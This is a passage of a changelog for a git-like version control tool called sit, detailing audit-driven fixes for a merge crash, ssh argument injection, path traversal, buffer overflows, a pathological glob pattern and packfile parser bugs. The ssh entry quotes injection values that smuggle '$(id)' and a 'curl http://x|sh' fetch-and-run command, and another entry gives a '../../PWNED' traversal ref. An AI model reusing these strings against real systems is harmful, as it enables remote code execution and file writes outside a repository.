A second, much wider audit pass run immediately after 1.3.7: **10 independent
auditors** across every module, **every** finding put through three adversarial
verifiers with a majority-refute kill rule, then a completeness critic. 36
candidates, 29 survived verification, ~26 unique after de-duplication. Full
report: [`docs/audit/2026-08-18-audit.md`](docs/audit/2026-08-18-audit.md).

**The worst defect in this release is not a security bug.** `sit merge`
SIGSEGV'd when one side appended a line and the other prepended one — an
everyday merge, no hostile input, no attacker — and on the paths that survived
it silently dropped one side's edits. **Anyone merging two branches could hit
this.** It is the first entry below for that reason.

No public-API change, but the fixes reach `[lib]` and `[lib.read]`, so **owl and
thoth inherit them and should be rebuilt.**

### Fixed — correctness

- **CRITICAL — `sit merge` crashed, or lost edits, on an insert-only hunk.**
  `three_way_line_merge` (`src/merge.cyr`) took a hunk's `base_end`
  unconditionally. A hunk that only *inserts* has `base_start == base_end`, so
  that assigned the walk cursor to itself; `hunk_starting_at` re-found the same
  hunk and re-appended its lines forever, past the output allocation —
  `append_line_to_buf` had no capacity argument at all. Reproduced with
  base `a,b` / ours `a,b,X1` / theirs `Z0,a,b` → **SIGSEGV**.

  Fixed by taking `base_end` only when the hunk actually consumes base lines (a
  pure insert emits its lines and leaves the cursor, which is the correct
  "insert before line b" semantics), and by giving `append_line_to_buf` a
  capacity so any future sizing miscount degrades to a conflict instead of
  smashing the heap. Both sides' hunks at one position are now applied rather
  than the second being dropped: the merge above now yields `Z0 a b X1`,
  matching git.

### Security

- **HIGH — `ssh://` argument and remote-command injection.** `_ssh_parse_url`'s
  header comment promised byte-whitelisting via `url_authority_path_valid`; it
  **never called it**, and `fetch`/`push` read the URL straight from
  `.sit/config` with only a scheme check, bypassing `remote_url_valid` entirely.
  Captured from the pre-fix build: argv
  `[-T] [--] [user@evil$(id)] [sit] [serve] [/repo;curl http://x|sh] [--stdio]`.
  OpenSSH joins the trailing argv into one string for the remote **login shell**
  (remote code execution on a legitimate server), and percent-expands the
  hostname into `ProxyCommand`/`LocalCommand` via `/bin/sh` (CVE-2023-51385
  class). Now whitelisted on all three components, with `%` additionally
  rejected in user/host.
- **HIGH — HEAD symref path traversal → arbitrary file write.**
  `read_head_ref_path()` returned the raw bytes after `ref: ` unvalidated, and
  `write_head_ref`/`reflog_head_move` concatenate that onto `.sit/` to build
  **write** paths. Verified: `.sit/HEAD` = `ref: ../../PWNED` made `sit commit`
  write 65 bytes outside the repository; `refs/heads/../../..` also passes
  `reflog_head_move`'s prefix test, appending reflog lines (carrying the commit
  message) to that path. Reachable from any repo whose `.sit/` came from outside.
  Now gated with `refname_valid` at the choke point, matching git's
  `check_refname_format()` on the referent.
- **HIGH — `serve --stdio` dispatched on a body it never received.** `req_end`
  was the client's *claimed* `Content-Length`, so every POST handler's
  completeness check became the tautology `X > X`; `serve_handle_put_object`
  then inflated up to 16 MiB over a 64 KiB buffer. Now bounded and refused when
  the claimed length exceeds the bytes read.
- **HIGH — remote `Content-Length` overflow (http + ssh clients).** With a value
  near i64 max, `body_off + clen` wraps negative and the framing test passes
  instantly, returning a "complete" response whose body was never read. New
  shared `content_length_sane()` applied at every site.
- **HIGH — `_wildmatch` catastrophic backtracking.** An **18-byte** ignore file
  (`*a*a*a*a*a*a*a*a*b`) plus a 64-char filename pinned a core indefinitely —
  `sit status` past a 15 s timeout at 100% CPU. Same matcher serves `.gitignore`
  on the owl/thoth read path. Bounded by a per-match step budget; exhaustion
  returns "no match", the safe direction (file reported, not hidden). 15 s → 4 ms.
  ⚠ This bounds the resource; the matcher is still worst-case exponential.
  Memoization is the proper fix and is on the roadmap — it was not taken here
  because the memo table would be allocated per (pattern, path) pair on a
  benchmarked hot path.
- **HIGH — `config_file_set` heap overflow.** Sized for **one** occurrence of the
  key while rewriting **every** matching line: 2000 duplicates + a 1000-byte
  value wrote **2,010,007 bytes into a 9,016-byte allocation**, exiting 0. Now
  counts matches first.
- **HIGH — four unbounded walks.** A crafted commit timestamp spun `iso8601`'s
  year-at-a-time stdlib walk for hours (clamped to the formatter's real domain,
  9999-12-31); `cmd_log`'s parent walk had no cycle bound (sit doesn't re-verify
  object hashes on read, so a hand-authored store can name itself parent);
  `flatten_tree` capped depth but not **node count** (Nᵏ expansion from a few
  hundred KB); and the worktree walk descended symlinks, recursing to the
  kernel's 40-deep `ELOOP` cap — now treated as leaves, which is also git's
  semantics.
- **MEDIUM — unvalidated object ids reached a SQL literal.** `read_object`
  memcpy'd 64 bytes verbatim into a patra string literal with no gate, from a
  dozen call sites; the unconditional copy also made a short string an OOB read.
  Gated at the choke point, covering every caller.
- **MEDIUM — `.git/config` hash-algo detection was an unanchored substring scan**
  for `sha256`, on the stated assumption that "the token appears nowhere else in
  a normal config". Any occurrence — remote URL, branch or **submodule name** —
  flipped a SHA-1 repo into 64-hex mode. The failure is silent and fails *open*
  at the reporting layer: `sit_repo_open` still returns 1 and the branch name is
  still right, but `sit_repo_status` reports a clean tree as **all files
  untracked**. Attacker-reachable: a submodule name from the attacker's
  `.gitmodules` is copied into the superproject's config by `git submodule
  update --init`. Now anchored to the `objectFormat` key.
- **MEDIUM — `tag -d` / `branch -d` skipped the `refname_valid` their create
  paths apply**, so the unlink target could escape `.sit/refs/`. **MEDIUM —
  `cmd_checkout`** read a ref without the S-11 hex gate.

### Added

- **`tests/integration/run.sh` scenario 11** — six S-25 regression assertions,
  proven non-vacuous against a 1.3.7 binary: the merge case fails there with
  **SIGSEGV 139** and with a lost edit, the glob case with **timeout 124**, the
  HEAD case by writing outside the repo, the symlink case by descending.
  ⚠ The config assertion passes on both builds — that overflow is silent
  adjacent-heap corruption with no shell-observable symptom, so it guards the
  functional round-trip, not the overflow.

### Deferred

Every CRITICAL and HIGH is fixed, plus four MEDIUMs. **Ten confirmed MEDIUM/LOW
findings are deliberately not fixed here** and are named individually in the
audit report and on the roadmap — none is a memory-safety defect. They include
`fsck --prune-now` vs silently-dropped tree entries, `sit_repo_branch` returning
unsanitized bytes to consumers, the wire commit-chain allocation cap, and
`lcs_diff`'s guard ordering (which refuses to diff any add/delete of a
>8192-line file).

## [1.3.7] — 2026-08-17 — hardening pass: two memory-safety defects in the git packfile reader

A full P(-1) audit / refactor / hardening pass over the whole tree. **The
`.git/` packfile reader was the one module with no fuzz target, and it is where
every serious finding landed** — three reproducible SIGSEGVs and a heap-memory
disclosure, all reachable from a *read-only* command against a repository the
user merely opened. Full report:
[`docs/audit/2026-08-17-audit.md`](docs/audit/2026-08-17-audit.md).

No public-API change; both dist bundles are byte-identical to 1.3.6 apart from
the version stamp, so owl / thoth are unaffected.

### Security

sit's `.git/` read-mode exists so consumers (owl, thoth) can report on
**arbitrary real-world git repositories** on disk — routinely cloned from
remotes the user does not control. The bytes in `.git/objects/pack/*.{idx,pack}`
are therefore attacker-controlled input on a no-privilege path, which is what
makes both of these matter.

- **HIGH — `_git_idx_lookup` trusted the `.idx` table geometry (out-of-bounds
  read → SIGSEGV).** `src/git_pack.cyr` validated the magic, the version word and
  `len >= 1032`, then computed **every subsequent table address from numbers
  inside the file**: the object count `N`, the fanout-derived binary-search
  bounds `lo`/`hi`, and both offset tables. A `.idx` whose fanout claims ~10⁹
  entries drives the first `_memcmp_n` gigabytes past the mapping. Reproduced as
  a crash three distinct ways (`huge_fanout`, `huge_N`, `large_offset_oob`) on
  nothing more than `sit cat-file <hash>`.

  **Fixed**: `N` is bounded by the real file length
  (`N > (len - 1032) / (rawlen + 8)` → reject), the fanout must be monotonic
  within `[0, N]`, and the large-offset entry — which sits *after* the size gate
  and so needs its own check — is bounded against `len` before `_be64` reads it.

- **HIGH — `_git_apply_delta` read past the delta buffer (127-byte heap
  disclosure).** The delta interpreter's literal opcode bounds-checked its
  **destination** but never its **source**: nothing verified
  `cur + lit <= delta_len`. A delta ending in a bare `0x7F` opcode copied 127
  bytes of adjacent heap into the reconstructed object — and because the attacker
  also chooses `result_size`, the function **returns success** and sit prints
  them. Observed output contained a live heap pointer (`0x7f8bb7000640`), i.e. an
  ASLR-defeating disclosure plus allocator metadata, through `sit cat-file`.

  **Fixed**: the literal is bounded against `delta_len` before the `memcpy`, and
  a COPY opcode's whole operand run is bounded before any of it is consumed.

- **Hardening on the same parser** (real missing guards; no demonstrated
  exploit — the corpus cases for these pass pre-fix too, because an earlier error
  path caught them first, and the audit records that distinction rather than
  overclaiming): the three pack varint decoders took **no length argument at
  all** and walked off the buffer on a trailing continuation bit (now
  length-bounded, run-capped at 10 bytes, and reject a wrapped accumulator that
  could otherwise overflow `size` negative past the `_PACK_MAX_OBJ` gate); the
  pack `offset` from the `.idx` is now required to satisfy `12 <= offset < plen`
  before becoming a load address; three `zlib_decompress` sites could be handed a
  negative length; an OFS_DELTA of distance 0 made an object its own delta base;
  and a REF_DELTA base oid could be read past the end of the pack.

- **LOW — `serve_handle_put_ref` guard off by one.** `rname_len >= 12` preceded
  `memeq(rname, "refs/remotes/", 13)`. The read stayed in bounds (the buffer is
  `rname_len + 1`; byte 12 is the NUL) and behaviour was correct, but the guard
  read as an overread. Tightened to `>= 13`. Found by a mechanical guard-vs-compare
  scan across the tree — the only instance.

### Added

- **`tests/integration/hostile_pack.py` + `packlib.py` — an 11-case hostile
  packfile corpus**, wired into `run.sh` (guarded on `python3`). It opens with a
  **positive control** that builds a valid pack + OFS_DELTA and asserts sit
  reconstructs it byte-for-byte; this is load-bearing, because the first draft of
  the corpus scored **7 false passes** from fixtures that bounced off an earlier
  error path without ever reaching the parser. Proven non-vacuous by A/B: the
  four defect cases fail against a pre-fix binary (three `exit=-11`, one
  `LEAK 127B`) and pass after.
- **Two fuzz harnesses** in `tests/sit.fcyr` closing the gap that hid the above:
  `fuzz_pack_varints` (500k rounds; cursor started at random in-range offsets
  *including the last byte*, plus a past-the-end cursor) and `fuzz_apply_delta`
  (200k rounds against a fixed base). ⚠ Without ASAN, fuzzing catches crashes but
  **not** a 127-byte overread into mapped heap — the disclosure is pinned by the
  deterministic corpus, which asserts on it directly.

### Changed

- **`_serve_rehash_and_insert` scanned the object framing header twice** for the
  type/length separator — once to prove a space existed, again to recover its
  index, because the first pass clobbered the cursor to force loop exit.
  Consolidated to a single flag-guarded pass.
- **Removed `src/lib/`** — 3.4 MB of stale, gitignored, unreferenced build
  artifacts from a pre-6.x toolchain (it still carried `base64.cyr` / `bigint.cyr`,
  folded into `bayan` back in cyrius 6.x), plus an empty `src/build/`. `src/` is
  now exactly the 22 source files.
- **`tests/integration/run.sh` no longer shadows its own `$ROOT`** — line 130
  assigned a commit hash over the repo-root path set at line 13. Latent while
  nothing read `$ROOT` afterwards; it broke the moment the new corpus step did.
  Renamed to `ROOT_COMMIT`.
- **Reformatted 15 files to the 6.5.x formatter** (13 of them untouched by this
  release — pre-existing drift, confirmed present at the 1.3.6 tag, that was
  failing `cyrius audit`). The only change is `#ifdef` / `#else` / `#endif`
  directives indented to their surrounding block.

  ⚠ **This hunk was verified, not assumed.** sit uses `#ifdef CYRIUS_TARGET_AGNOS`
  to select between AGNOS and Linux **syscall shapes** (`sit_mkdir` / `sit_rmdir`
  in `util.cyr`, the lstat degradation in `validate.cyr` / `serve.cyr`, the ssh
  spawn path in `wire_ssh.cyr`). If cyrius's preprocessor were column-sensitive,
  indenting them would silently select the wrong branch — and **no Linux test run
  could catch it**, because Linux would still take the Linux branch; it would
  surface only on AGNOS, as a repeat of the exact ABI class 1.3.3–1.3.5 spent
  three releases fixing. Checked by building **both targets before and after** the
  reformat and comparing binaries: `sha256` **identical on Linux and on
  `--agnos`**, DCE included. Cosmetic, confirmed safe.
- **`.gitignore`**: added `__pycache__/` / `*.pyc` (the new integration fixtures
  are Python).

### Verified

- 282 unit / **70 integration** (was 58; +12 from the hostile corpus) / **9 fuzz
  harnesses** (was 7) / lint 0 warnings / `cyrius audit` / benchmarks — all green.
  `--agnos` clean with and without DCE.
- **No benchmark regression**: max |delta| 7.0%, on a sub-microsecond measurement
  (`sha256-64B`, 676ns → 723ns) on an unpinned box; no benchmarked path was
  touched.
- **Dead-code audit**: five uncalled functions, all five kept. `sit_repo_branch` /
  `sit_repo_status` are public API (ADR 0009); `build_merge_commit` is a
  documented intentional wrapper; `sf_mkdir` / `sf_stat` were **considered for
  deletion and deliberately kept** — an asymmetric `sf_*` family is a trap that
  sends the next caller to raw `xstat` / `sit_mkdir`, which is the exact
  unprefixed-path bug class 1.3.4 spent a release fixing. DCE strips both.
- **Reviewed and clean**: no `sys_system` anywhere; `exec_vec` argv fully
  controlled; `tree_entry_name_valid` / `tree_flat_path_valid` traversal defenses;
  `parse_tree`, `_git_read_loose` and `_git_packed_ref_lookup` bounds; the push
  rehash trust boundary; the ref-write allowlist; all `var buf[N]` sizings.

## [1.3.6] — 2026-08-17 — cyrius `6.5.24` + deps to latest, and the four first-party layers stop being git deps

A toolchain and dependency refresh whose substance is a **packaging correction**:
`sakshi` / `sankoch` / `sigil` / `patra` are all folded into the cyrius stdlib
snapshot, and carrying `[deps.<name>]` git pins for them was actively wrong for a
project that publishes a bundle. The pins are gone; all four are now `[deps].stdlib`
leaves. See **Fixed** — this is the reason to take this release.

No behaviour change and no public-API change: both dist bundles are byte-identical
to 1.3.5 apart from the version stamp, so downstream consumers (owl, thoth) are
unaffected.

### Fixed

- **A git pin on a stdlib-folded module downgrades every consumer downstream of
  it, and drops the module from the bundle's dep sidecar.** Through 1.3.5 sit
  declared its four first-party layers as `[deps.<name>]` git blocks. Both failure
  modes were live:

  1. **The pin overrides the fold.** `cyrius deps` overlays a git dep's resolution
     *on top of* the `lib sync --full` snapshot on every build, recursing through
     sibling manifests — so the pin does not merely select a version for sit, it
     pushes that file onto anything reaching sit transitively. The only signal is
     an unnamed `N bundled lib(s) differ` shadow warning, and `deps --verify`
     cannot catch it because the lock is written *from disk* and therefore records
     the hash of the downgraded file. patra hit this four levels deep (its 1.13.0)
     and sigil independently (3.12.7); both dropped their pins for this reason.

  2. **The bundle sidecar loses the module.** On a bundle-publishing project a git
     dep makes `cyrius distlib` reclassify the module out of the stdlib leaves.
     Measured at 1.3.5's shape: `dist/sit.cyr` referenced **27 symbols** across
     sigil / sankoch / patra (`patra_*`, `zlib_compress` / `zlib_decompress`,
     `hash_data`, `hex_*`, `ed25519_*`, `pem_decode_certs`) while `dist/sit.deps`
     listed only the 34 stdlib leaves and **none of the three modules that define
     them** — so a consumer building from bundle + sidecar could not resolve them
     and had to hand-declare the deps. kavach hit the same reclassification.

  Both are closed by moving all four into `[deps].stdlib`. `dist/sit.deps` now
  declares 38 leaves including `sakshi` / `sankoch` / `sigil` / `patra`; `cyrius.lock`
  drops from 4 commit-pinned entries to none, and the toolchain pin in `[package]`
  becomes the single lever for all four versions. The `[deps.<name>]` shape must not
  come back — the rationale is recorded inline in `cyrius.cyml`.

### Changed

- **Toolchain pin `6.5.4` → `6.5.24`** (20 patch releases). Source needed no changes
  to build or pass. The folded versions this snapshot ships are exactly the current
  latest of each, which is what the dep bumps below resolve to:

  | Dep | 1.3.5 | 1.3.6 | Folded by |
  |---|---|---|---|
  | sakshi | 2.4.7 | **2.4.10** | cyrius 6.5.16 |
  | sankoch | 2.7.6 | **2.7.7** | cyrius 6.5.17 |
  | sigil | 3.12.2 | **3.12.9** | cyrius 6.5.22 |
  | patra | 1.12.12 | **1.13.0** | cyrius 6.5.20 |

- **Binary 14.84 MB → 2.84 MB** (2,977,624 bytes, DCE, still statically linked with
  no dynamic dependencies). Entirely from sigil 3.12.9, which localised the banked
  RSA sign / verify and bignum workspaces and removed 9.53 MiB of `.bss`. sit
  references none of that surface; the reduction is inherited, not earned here.

- **CI / release workflows**: the "Resolve dependencies" step comments no longer
  describe `[deps.X]` git crates. `cyrius deps` is retained as a no-op guard that
  fails loudly if a git dep is ever re-added without a matching `lib/` layout.

### Verified

Each dep bump was checked against its actual diff rather than its changelog, per the
rule that a routine refresh in the compression or storage layer can hide an integrity
fix (the >1 MiB corruption sankoch 2.7.6 carried into 1.3.5 is the precedent).

- **patra 1.12.12 → 1.13.0 is a minor bump with zero logic change.** Diffing the two
  published bundles gives **three** hunks: the version stamp, `#ifdef` / `#else` /
  `#endif` directives indented to their block in `_wal_gen_salts`, and one
  continuation-line indent in a `row_read_int` call. No storage-format change is
  possible from that diff. (The indented-directive hunk is the one that could bite —
  `_wal_gen_salts` uses `#ifdef` to select between `sys_getrandom`, a raw syscall and
  the agnos `SYS_TIME_UNIX` fallback — but cyrius's preprocessor is not
  column-sensitive, and sit builds and passes on both Linux and `--agnos`.)
- **sankoch 2.7.6 → 2.7.7 does not touch the compression core.** The diff is purely
  additive in the ZIP layer — 11 new functions, all `zip_*` / `_zip_*` plus
  `_sankoch_alloc_via`. No change to deflate / inflate / zlib / LZ77 / Huffman, which
  is sit's entire consumed data path (`zlib_compress` at `src/object_db.cyr:176`).
- **sigil 3.12.2 → 3.12.9 spans a breaking rename and four RSA security releases,
  both off sit's path.** 3.12.8 renamed the 14 bare `err_*` constructors to
  `sigil_err_*`; sit's own source references no `err_*` symbol. 3.12.3–3.12.6 fixed a
  forged-signature bypass in banked RSA PKCS#1 v1.5 and PSS *verify*; sit signs and
  verifies with **ed25519 only** and never calls the RSA surface. All 10 sigil symbols
  sit consumes are still defined and behaviour-identical, pinned by the existing
  SHA-256 known-answer and ed25519 sign/verify roundtrip tests.
- **cyrius 6.5.20's `switch` / `match` miscompile does not apply.** That fix covers a
  case body left by anything other than `return`; sit contains no `switch` statement
  (the string appears only in comments and help text).

- 282 unit / 58 integration / fuzz (7 harnesses, 10.3M+ rounds) / lint (0 warnings) /
  audit / benchmarks all green. `--agnos` builds clean with and without DCE. Both dist
  profiles regenerated at 1.3.6, byte-identical to 1.3.5 apart from the version stamp.

## [1.3.5] — 2026-07-31 — sankoch `2.7.6` (>1 MiB object corruption) + cyrius `6.5.4` + AGNOS ssh-reap ABI

Nominally a toolchain and dependency refresh, but the sankoch bump carries a
**silent data-corruption fix that affects every sit release up to and including
1.3.4**: a compressible object larger than 1 MiB could be written to the object
store as a zlib stream that does not decode back to its input. See **Security**
below — this is the reason to take this release. Cyrius `6.5.4` additionally promotes
syscall-arity mismatches from a warning to a hard error, which caught the last
Linux-shaped syscall in the ssh transport (`wire_ssh_close`'s child reap).

No public-API change: both dist bundles are byte-identical to 1.3.4 apart from
the version stamp, so downstream consumers (owl, thoth) are unaffected.
**Linux/macOS behaviour is otherwise unchanged.**

### Security
- **Compressible objects larger than 1 MiB could be silently corrupted on write
  (all releases ≤ 1.3.4).** sit compresses every object it stores through a
  single call site —
  `zlib_compress` at [`src/object_db.cyr:176`](src/object_db.cyr) — which routes
  into sankoch's batch DEFLATE chunker. In sankoch ≤ 2.7.5 that chunker resumed
  each 1 MiB block at `block_end` while the block encoder had legitimately
  overshot it by up to `LZ77_MAX_MATCH` (258) bytes, so the overshoot was
  encoded **twice**. The resulting stream decodes longer than the input and
  fails its own checksum. Both Huffman paths were affected (sit compresses at
  level 6, the dynamic path), so no level was a workaround. Fixed upstream in
  **sankoch 2.7.6** — the chunker now resumes at where the encoder actually
  stopped (`_deflate_block_reached`) and emits a closing empty final block when
  the overshoot consumed the tail before any block carried `BFINAL`.

  Verified by direct A/B repro against both pins (same program, same input,
  `zlib_compress` → `zlib_decompress` → byte-compare):

  | Input | sankoch 2.4.9 (1.3.4's pin) | sankoch 2.7.6 (1.3.5) |
  |---|---|---|
  | 512 KiB | OK roundtrip | OK roundtrip |
  | 1 MiB exactly | OK roundtrip | OK roundtrip |
  | 2.5 MiB | **decompress fails — corrupt** | OK roundtrip |

  The threshold is *strictly greater than* 1 MiB (`DEFLATE_BLOCK_SIZE`): at
  exactly 1 MiB the first block is already final and no second block is emitted.
  Because sit compresses the *framed* object (`<type> <len>\0<content>`), the
  practical trigger is a blob a few bytes under 1 MiB or larger. Commits and
  trees are far below the threshold and were never affected.

  The corruption is **data-dependent, not size-deterministic**: it requires an
  LZ77 match that begins just below a block boundary and extends past it, so
  incompressible content over 1 MiB (already-compressed archives, media,
  encrypted blobs) stores and reads back fine, while compressible content of the
  same size does not. A repo can therefore hold large files and still be clean —
  run `fsck` rather than inferring from file sizes.

  The defect is older than the 2.4.9 pin: the same `sp = block_end` chunker is
  present in every sankoch sit has vendored back to the v0.8.x line, so any
  release in roughly **v0.8.0 – v1.3.4** could produce it.

  **Impact on existing repositories.** Corruption happened at *write* time, so
  upgrading does not repair objects already on disk — a repo written by
  sit ≤ 1.3.4 that ever committed a >1 MiB file still holds bad objects.
  `sit fsck` detects them: `read_object` cannot decompress the stream, so each
  is reported as `unreadable <hex>` on stderr and counted in the `bad` total.

  ```bash
  sit fsck
  ```

  If `fsck` reports `unreadable` objects, the affected blobs must be re-added
  from the working tree (or re-fetched from a remote whose copy predates the
  bug or was written by a fixed sit) — the compressed bytes carry no recoverable
  copy of the lost content. Note that `fsck --prune` will **not** remove them:
  it refuses to run when `bad > 0`, exactly to avoid deleting around corruption.

### Changed
- **Cyrius toolchain `6.4.25 → 6.5.4`** (`cyrius.cyml [package].cyrius`) — the
  current 6.5.x line; clears the manifest-vs-wrapper pin drift. Two knock-on
  effects on sit's build, both improvements:
  - **Syscall-arity checking is now a hard error**, not a warning. This is what
    caught the `sys_waitpid` bug below — under `6.4.25` the `--agnos` build
    emitted a warning and produced a binary with a miscompiled call.
  - **`lib/thread.cyr` no longer defines `mutex_*`** — `sync` is now the sole
    owner (6 definitions). The three benign
    `duplicate fn 'mutex_*' (last definition wins)` warnings sit had carried
    since the `sync` pull-in are **gone**. `thread` still cannot be dropped from
    `[deps].stdlib`: sigil references `thread_join` (parallel-hash path) and
    sandhi references the channel machinery (`chan_new` / `chan_send`). The
    stale rationale comment in `cyrius.cyml` was rewritten to match.
  - `cyrius.lock` re-resolved: **105 → 65 deps locked** (4 commit-pinned). The
    6.5 line no longer over-pulls stdlib transitives; sit's `[deps].stdlib` list
    is unchanged and every consumed symbol still resolves.
- **Dependency refresh — all git-crate pins to latest:**
  - **sankoch `2.4.9 → 2.7.6`** — a three-minor jump (2.5 / 2.6 / 2.7 lines)
    through git's compression layer, carrying the >1 MiB corruption fix in
    **Security** above. sit's consumed surface is three symbols
    (`zlib_compress`, `zlib_decompress`, `ERR_BUFFER_TOO_SMALL`); none changed
    arity, and the public API is additive across all three minors (new zstd /
    tar / ZIP containers sit does not use). Two behavioural changes worth
    noting even though they are off sit's path: xz streams with
    `--check=sha256` now fail closed with `ERR_UNSUPPORTED_FORMAT` (2.5.9), and
    `zstd_decompress` now decodes all frames of a concatenated `.zst` rather
    than returning frame 1 as success (2.5.10). One change *does* newly reach
    sit: 2.5.10 extended sankoch's 16 MiB `DECOMPRESS_MAX_OUTPUT` ceiling to
    cover stored (uncompressed) DEFLATE blocks. Eight of sit's nine
    `zlib_decompress` sites already cap their destination at exactly 16 MiB and
    hit the buffer check first, so they are unaffected; the three in
    [`src/git_pack.cyr`](src/git_pack.cyr) size their buffer from the pack
    header instead, so a **git packfile object over 16 MiB built from stored
    blocks** now fails closed with `-ERR_OUTPUT_LIMIT` where 2.4.9 decoded it.
    Huffman-coded objects that large already failed this way, so this only
    closes the stored-block loophole — it is a clean read failure, never
    corruption, and needs no code change. `_PACK_MAX_OBJ` (256 MiB) gained a
    comment recording that sankoch's 16 MiB ceiling, not it, is the effective
    bound. Compression is marginally faster, decompression flat — see the
    benchmark table below.
  - **sigil `3.10.0 → 3.12.2`** — sit's consumed surface is ten symbols
    (`hash_data`, `hex_encode`, `hex_decode`, `hex_decode_into`, `hex_is_valid`,
    the four ed25519 verbs, and `pem_decode_certs` for `serve --tls`), all
    unchanged in arity across all 45 call sites. The range's security fixes
    (authenticode byte-range, PE-parser hardening, a 144-byte leak) are entirely
    off sit's path. **3.12.1 requires cyrius ≥ 6.4.65**, cleared by the pin
    above, and moves sigil's crypto-bank off hardcoded thread-local slot 8 —
    permanently closing a collision class with patra (slots 0–4) that sit was
    uniquely exposed to by linking both. SHA-256 known-answer and ed25519
    sign/verify roundtrip tests pass unchanged; `key generate` → `commit -S` →
    `verify-commit` verified end-to-end.
  - **patra `1.12.9 → 1.12.12`** — object-store patch refresh; both `COL_BYTES`
    roundtrip tests (small + overflow-page) pass unchanged.
  - **sakshi `2.4.4 → 2.4.7`** — test-harness patch refresh, no public-surface
    impact for sit.
  Both dist profiles regenerated at 1.3.5 (`dist/sit.cyr` 13,697 lines,
  `dist/sit-read.cyr` 8,806 lines); the `serve_build_capabilities()` version
  stamp tracks VERSION (`"sit":"1.3.5"`).
- **`[deps].stdlib` gains `thread_local`.** sigil (≥ 3.12.1, crypto-bank slot)
  and patra (1.12.12, which migrated its five thread-local slots off hardcoded
  indices) both now call `thread_local_alloc` / `_get` / `_set` on hot paths.
  cyrius 6.5.4 resolves the module transitively, so this is declaration hygiene
  rather than a live fix — but an undeclared module of this class fails at
  *runtime*, not build time, which is exactly how the missing `random` module
  made `sit key generate` SIGILL (exit 132) at v1.0.2. Declared rather than left
  to the transitive arc; `key generate` → `commit -S` → `verify-commit` verified.

### Added
- **`test_sankoch_zlib_large_object`** (`tests/sit.tcyr`) — pins sankoch's 1 MiB
  `DEFLATE_BLOCK_SIZE` chunker boundary with 512 KiB / 1 MiB / 2.5 MiB
  compress → decompress → byte-compare roundtrips. The pre-existing zlib
  roundtrip group compresses an 88-byte string and never reaches the chunker,
  which is why the corruption above survived to 1.3.4. Confirmed to **fail
  against sankoch 2.4.9 and pass against 2.7.6** using the same fill pattern, so
  it is a genuine regression test rather than a tautology. Unit assertions
  273 → 282.

### Fixed
- **AGNOS ssh-reap ABI: `wire_ssh_close` called `sys_waitpid` with the Linux
  3-argument shape.** agnos declares `sys_waitpid(pid)` (1 arg) against Linux's
  `sys_waitpid(pid, status_ptr, options)` (3 args), so
  `sys_waitpid(pid, &status_buf, 0)` was wrong on that target. v1.3.3 gated the
  ssh **spawn** path (`fork` / `exec` / `access`) out of the `--agnos` build but
  the **reap** in `wire_ssh_close` sits after that `#endif` and was missed. The
  call is dead code on agnos — `wire_ssh_open` early-returns `0` there, so no
  handle ever carries a pid — but the arity check is *static*, not
  reachability-based, so it has to go textually. Wrapped the reap in
  `#ifndef CYRIUS_TARGET_AGNOS`, matching the gating style `wire_ssh_open`
  already uses. Completes the AGNOS syscall-ABI sweep started in 1.3.3 (ssh
  spawn) and continued in 1.3.4 (FS syscalls). **Linux behaviour byte-identical**
  — the `#ifndef` removes code only on agnos. `cyrius build --agnos` → OK, and
  `CYRIUS_DCE=1 cyrius build --agnos` → OK.

### Verification
- 282 unit / 58 integration pass, 0 failed; `cyrius run tests/sit.fcyr` reports
  no crashes across all seven harnesses (including `want_frame_decoder` at 10M
  rounds); `cyrius audit` green.
- `cyrius build --agnos` and `CYRIUS_DCE=1 cyrius build --agnos` both OK.
- `dist/sit.cyr` / `dist/sit-read.cyr` diff vs 1.3.4 is **three lines** — two
  `# Version:` headers and the capabilities stamp. No public-API change.
- Benchmarks (`cyrius bench`), against the last recorded runs — the compression
  and hashing paths are the ones the sankoch/sigil bumps touch:

  | Benchmark | Prior | 1.3.5 | Delta |
  |---|---|---|---|
  | `zlib-compress-65536B` | 1.158 ms (v0.6.12) | 1.110 ms | ~4% faster |
  | `zlib-decompress-65536B` | 346 µs (v0.6.12) | 348.8 µs | flat (noise) |
  | `sha256-65536B` | 195 µs (v0.9.0) | 194.5 µs | flat |
  | `blob-hash-1048576B` | 5.189 ms (v0.9.0) | 5.129 ms | flat |

## [1.3.4] — 2026-07-08 — AGNOS FS-syscall ABI + cyrius `6.4.25` + dep refresh

Makes sit's low-level filesystem operations ABI-correct on AGNOS (they compiled
`--agnos` but silently miscompiled at runtime off Linux) and refreshes the
toolchain plus every git-crate dependency to the current line. The **patra**
bump (`→ 1.12.9`) is the last-mile unblock for the AGNOS object-write path — its
`.patra` opens are now ABI-correct — so `init` / `add` / `status` all run under
mirshi on the AGNOS binary. **Linux/macOS behaviour is unchanged throughout.**

### Changed
- **Cyrius toolchain `6.4.21 → 6.4.25`** (`cyrius.cyml [package].cyrius`) — the
  current 6.4.x line; clears the manifest-vs-`cycc` pin-drift warning. sit's
  consumed surface is unchanged. `cyrius.lock` re-resolved (105 deps locked).
- **Dependency refresh — all git-crate pins to latest:**
  - **patra `1.12.7 → 1.12.9`** — `.patra` file opens now work on AGNOS. patra
    routes its five path-taking opens through the stdlib `file_open` ABI bridge
    (its own `1.12.9` fix) instead of raw `sys_open`, which on AGNOS misread the
    Linux flags as a byte length → `patra: cannot open or create file`. This is
    what unblocks `sit add` / `commit` on AGNOS. Linux behaviour unchanged.
  - **sigil `3.9.9 → 3.10.0`** — additive only (native UEFI Authenticode PE
    signing); sit calls `hash_data` / `hex_encode` / `hex_decode` / ed25519
    verbs only — none affected.
  - **sankoch `2.4.8 → 2.4.9`** and **sakshi `2.4.3 → 2.4.4`** — patch refresh,
    no public-surface impact for sit.
  Both dist profiles regenerated at 1.3.4 (`dist/sit.cyr`, `dist/sit-read.cyr`);
  the `serve_build_capabilities()` version stamp tracks VERSION (`"sit":"1.3.4"`).

### Fixed
- **AGNOS FS-syscall ABI: sit's low-level path syscalls were Linux-shaped and
  miscompiled off Linux.** `--agnos` builds (cyrius only warns on arity) but
  every raw `sys_*` that takes a path was wrong at runtime under mirshi: agnos
  carries an explicit byte length and reorders flags (`sys_open(name, namelen,
  flags)`, `sys_stat(path, pathlen, statbuf)`, `sys_mkdir/rmdir/unlink(path,
  pathlen)`), so a Linux-shaped `sys_open(path, flags, mode)` landed `flags` in
  `namelen` — a silent miscompile (no `ud2`). Same conversion class fixed in
  darshini. Routed every site through the stdlib's portable length-carrying
  wrappers (io.cyr `file_open` / `xstat` / `xunlink`, agnos-aware since cyrius
  6.2.26) plus two sit-local bridges (`sit_mkdir` / `sit_rmdir`) for the mkdir/
